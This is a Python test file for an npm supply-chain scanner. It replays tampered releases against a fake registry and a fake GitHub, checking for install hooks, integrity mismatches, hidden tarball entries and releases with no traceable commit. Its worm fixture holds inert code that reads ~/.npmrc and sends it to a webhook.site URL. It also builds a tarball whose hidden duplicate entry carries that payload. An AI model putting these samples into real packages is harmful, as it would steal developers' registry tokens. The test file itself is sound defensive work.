"""End-to-end replays against a fake registry and a fake GitHub."""

import io
import json
import tarfile

import pytest
from helpers import FakeWeb, integrity, package_json

from suplens import http, report
from suplens.check import check_release
from suplens.findings import Severity

CLEAN = {"package.json": package_json(), "index.js": "module.exports = (s) => s.padStart(2);\n"}

# Shaped like the 2025-2026 npm worms: a new postinstall hook runs a bundled file that is not in
# the repository, reads ~/.npmrc and ships it to a webhook. Inert: these are just strings.
WORM = {
    "package.json": package_json(scripts={"postinstall": "node bundle.js"}),
    "index.js": CLEAN["index.js"],
    "bundle.js": (
        "const t = require('fs').readFileSync(process.env.HOME + '/.npmrc');\n"
        "require('https').request('https://webhook.site/x').end(t);\n"
    ),
}


def _web():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": WORM}, git_heads={"1.0.1": "f00d"})
    web.repo_archive("acme/widget", "v1.0.0", CLEAN)
    # The attacker published from a stolen token: no commit f00d and no v1.0.1 tag upstream.
    return web


def test_replay_worm_release_is_suspicious():
    result = check_release("widget", "1.0.1", fetch=_web())
    rules = {f.rule for f in result.findings}
    assert result.verdict == "suspicious"
    assert {
        "install-script",
        "credential-files",
        "exfiltration-shape",
        "release-commit-missing",
        "no-source-ref",
    } <= rules


def test_worm_detected_against_source_when_tag_exists():
    web = _web()
    web.repo_archive("acme/widget", "v1.0.1", CLEAN)
    result = check_release("widget", "1.0.1", previous="1.0.0", fetch=web)
    rules = {f.rule for f in result.findings if "repository" in f.message or "v1.0.1" in f.message}
    assert {"install-script", "file-not-in-repo"} <= rules


def test_clean_release_is_ok():
    web = FakeWeb()
    v2 = {**CLEAN, "index.js": CLEAN["index.js"] + "// faster\n"}
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": v2})
    web.repo_archive("acme/widget", "v1.0.1", v2)
    result = check_release("widget", "1.0.1", fetch=web)
    assert result.verdict == "ok", result.findings


def test_reports():
    result = check_release("widget", "1.0.1", fetch=_web())
    data = json.loads(report.to_json(result))
    assert data["verdict"] == "suspicious"
    assert data["findings"][0]["severity"] == "high"
    text = report.to_text(result)
    assert text.startswith("widget@1.0.1") and "SUSPICIOUS" in text


def test_source_failure_makes_the_check_incomplete():
    web = FakeWeb()
    v2 = {**CLEAN, "index.js": CLEAN["index.js"] + "// faster\n"}
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": v2})

    def fetch(url):
        if "codeload" in url:
            raise http.HTTPError(url, 403, "Forbidden")
        return web(url)

    result = check_release("widget", "1.0.1", fetch=fetch)
    assert result.verdict == "ok" and not result.complete
    assert "403" in result.errors[0]
    data = json.loads(report.to_json(result))
    assert data["complete"] is False and data["errors"]
    assert "INCOMPLETE" in report.to_text(result)


def test_findings_survive_a_source_failure():
    web = _web()

    def fetch(url):
        if "codeload" in url:
            raise http.HTTPError(url, 500, "Server Error")
        return web(url)

    result = check_release("widget", "1.0.1", fetch=fetch)
    assert result.verdict == "suspicious" and not result.complete


def test_explicit_previous_is_reported():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.1.0": CLEAN, "1.2.0": CLEAN})
    result = check_release("widget", "1.2.0", previous="1.0.0", compare_source=False, fetch=web)
    assert result.release.previous_version == "1.1.0"
    assert json.loads(report.to_json(result))["previous_version"] == "1.0.0"
    assert "compared with 1.0.0" in report.to_text(result)


def test_previous_release_failure_still_compares_with_source():
    web = _web()
    web.repo_archive("acme/widget", "v1.0.1", CLEAN)
    old_tarball = "https://registry.npmjs.org/widget/-/widget-1.0.0.tgz"

    def fetch(url):
        if url == old_tarball:
            raise http.HTTPError(url, 503, "Service Unavailable")
        return web(url)

    result = check_release("widget", "1.0.1", fetch=fetch)
    assert not result.complete and "previous release 1.0.0" in result.errors[0]
    # The repository comparison still ran and caught the worm.
    assert {"install-script", "file-not-in-repo"} <= {f.rule for f in result.findings}
    assert result.verdict == "suspicious"


def test_unknown_previous_version_is_incomplete():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    result = check_release("widget", "1.0.1", previous="0.9.9", compare_source=False, fetch=web)
    assert result.verdict == "ok" and not result.complete


def test_typo_in_ref_is_incomplete_not_ok():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    web.repo_archive("acme/widget", "v1.0.1", CLEAN)
    result = check_release("widget", "1.0.1", ref="v1.0.l", fetch=web)
    assert not result.complete and "not found" in result.errors[0]


def test_maintainer_mode_raises_untraceable_releases():
    web = FakeWeb()
    v2 = {**CLEAN, "index.js": CLEAN["index.js"] + "// faster\n"}
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": v2}, git_heads={"1.0.1": "beef"})
    # Neither the gitHead commit nor any tag exists upstream.
    plain = {f.rule: f.severity for f in check_release("widget", "1.0.1", fetch=web).findings}
    strict = {
        f.rule: f.severity
        for f in check_release("widget", "1.0.1", fetch=web, maintainer=True).findings
    }
    assert plain["release-commit-missing"] == Severity.MEDIUM
    assert plain["no-source-ref"] == Severity.LOW
    assert strict["release-commit-missing"] == Severity.HIGH
    assert strict["no-source-ref"] == Severity.HIGH


def test_maintainer_mode_untraceable_release_is_suspicious():
    # A clean-looking tarball republished from a stolen token: no gitHead, no tag.
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    assert check_release("widget", "1.0.1", fetch=web, maintainer=True).verdict == "suspicious"
    assert check_release("widget", "1.0.1", fetch=web).verdict == "ok"


def test_tarball_anomalies_are_findings():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for path, content in [("package/index.js", b"a"), ("package/index.js", b"b")]:
            info = tarfile.TarInfo(path)
            info.size = len(content)
            tar.addfile(info, io.BytesIO(content))
    tgz = buf.getvalue()
    url = "https://registry.npmjs.org/widget/-/widget-1.0.1.tgz"
    web.routes[url] = tgz
    packument_url = "https://registry.npmjs.org/widget"
    data = json.loads(web.routes[packument_url])
    data["versions"]["1.0.1"]["dist"]["integrity"] = integrity(tgz)
    web.routes[packument_url] = json.dumps(data).encode()
    result = check_release("widget", "1.0.1", compare_source=False, fetch=web)
    found = {f.rule: f for f in result.findings}
    assert "duplicate" in found["tarball-anomaly"].evidence[0]
    assert result.verdict == "review"


def test_integrity_mismatch_is_a_high_finding():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    url = "https://registry.npmjs.org/widget/-/widget-1.0.1.tgz"
    web.routes[url] = web.routes[url] + b"tampered"
    result = check_release("widget", "1.0.1", fetch=web)
    assert [f.rule for f in result.findings] == ["integrity-mismatch"]
    assert result.verdict == "suspicious"


def test_oversized_tarball_is_a_high_finding(monkeypatch):
    monkeypatch.setattr("suplens.npm.read_tar_gz", _limited_reader)
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": {**CLEAN, "pad.bin": "0" * 100}})
    result = check_release("widget", "1.0.1", fetch=web)
    assert [f.rule for f in result.findings] == ["oversized-tarball"]
    assert result.verdict == "suspicious"


def _limited_reader(data, strip_components=1):
    from suplens.archive import read_tar_gz

    return read_tar_gz(data, strip_components=strip_components, max_file_size=10)


def test_corrupt_tarball_is_a_high_finding():
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    url = "https://registry.npmjs.org/widget/-/widget-1.0.1.tgz"
    web.routes[url] = b"not a tarball"
    data = json.loads(web.routes["https://registry.npmjs.org/widget"])
    data["versions"]["1.0.1"]["dist"]["integrity"] = integrity(b"not a tarball")
    web.routes["https://registry.npmjs.org/widget"] = json.dumps(data).encode()
    result = check_release("widget", "1.0.1", fetch=web)
    assert [f.rule for f in result.findings] == ["unreadable-tarball"]


API = "https://api.github.com/repos/acme/widget"


def _fork_web(*, reachable: bool):
    web = FakeWeb()
    v2 = {**CLEAN, "index.js": CLEAN["index.js"] + "// faster\n"}
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": v2}, git_heads={"1.0.1": "cafe"})
    web.repo_archive("acme/widget", "cafe", v2)  # served even if only pushed to a fork
    web.routes[f"{API}/commits/cafe"] = json.dumps({"sha": "cafe"}).encode()
    web.routes[API] = json.dumps({"default_branch": "main"}).encode()
    status = "behind" if reachable else "diverged"
    web.routes[f"{API}/compare/main...cafe"] = json.dumps({"status": status}).encode()
    web.routes[f"{API}/commits/cafe/branches-where-head"] = b"[]"
    return web


def test_maintainer_mode_rejects_a_git_head_outside_the_repo_history():
    result = check_release("widget", "1.0.1", fetch=_fork_web(reachable=False), maintainer=True)
    rules = {f.rule: f.severity for f in result.findings}
    assert rules["release-commit-unreachable"] == Severity.HIGH
    assert result.source.tree is None  # the fork's tree is not used as the reference
    assert result.verdict == "suspicious"


def test_maintainer_mode_accepts_a_git_head_on_the_default_branch():
    result = check_release("widget", "1.0.1", fetch=_fork_web(reachable=True), maintainer=True)
    assert result.source.tree.ref == "cafe"
    assert result.verdict == "ok", result.findings


def test_check_mode_does_not_call_the_github_api():
    web = _fork_web(reachable=False)
    check_release("widget", "1.0.1", fetch=web)
    assert not any(u.startswith(API) for u in web.requested)


def test_hidden_entries_make_the_release_suspicious():
    import gzip

    def entry(name, content):
        info = tarfile.TarInfo(name)
        info.size = len(content)
        return info.tobuf(format=tarfile.USTAR_FORMAT) + content + b"\0" * (-len(content) % 512)

    tgz = gzip.compress(
        entry("package/package.json", CLEAN["package.json"].encode())
        + entry("package/index.js", CLEAN["index.js"].encode())
        + b"\0" * 512
        + entry("package/index.js", WORM["bundle.js"].encode())
        + b"\0" * 1024
    )
    web = FakeWeb()
    web.publish("widget", {"1.0.0": CLEAN, "1.0.1": CLEAN})
    url = "https://registry.npmjs.org/widget/-/widget-1.0.1.tgz"
    web.routes[url] = tgz
    data = json.loads(web.routes["https://registry.npmjs.org/widget"])
    data["versions"]["1.0.1"]["dist"]["integrity"] = integrity(tgz)
    web.routes["https://registry.npmjs.org/widget"] = json.dumps(data).encode()
    result = check_release("widget", "1.0.1", compare_source=False, fetch=web)
    rules = {f.rule for f in result.findings}
    # What npm installs (the second index.js) is what gets analysed, and the trick is flagged.
    assert {"tarball-hidden-entries", "credential-files", "exfiltration-shape"} <= rules
    assert result.verdict == "suspicious"


@pytest.mark.parametrize("annotated", [False, True])
def test_maintainer_mode_accepts_a_tagged_backport(annotated):
    # The 1.x maintenance branch moved on and the repo has hundreds of tags, but v1.0.1
    # itself points at the release commit.
    web = _fork_web(reachable=False)
    if annotated:
        web.routes[f"{API}/git/ref/tags/v1.0.1"] = json.dumps(
            {"object": {"type": "tag", "sha": "t1"}}
        ).encode()
        web.routes[f"{API}/git/tags/t1"] = json.dumps(
            {"object": {"type": "commit", "sha": "cafe"}}
        ).encode()
    else:
        web.routes[f"{API}/git/ref/tags/v1.0.1"] = json.dumps(
            {"object": {"type": "commit", "sha": "cafe"}}
        ).encode()
    result = check_release("widget", "1.0.1", fetch=web, maintainer=True)
    assert "release-commit-unreachable" not in {f.rule for f in result.findings}
    assert result.source.tree.ref == "cafe"


def test_a_tag_pointing_elsewhere_does_not_vouch_for_the_commit():
    web = _fork_web(reachable=False)
    web.routes[f"{API}/git/ref/tags/v1.0.1"] = json.dumps(
        {"object": {"type": "commit", "sha": "0ther"}}
    ).encode()
    result = check_release("widget", "1.0.1", fetch=web, maintainer=True)
    assert "release-commit-unreachable" in {f.rule for f in result.findings}
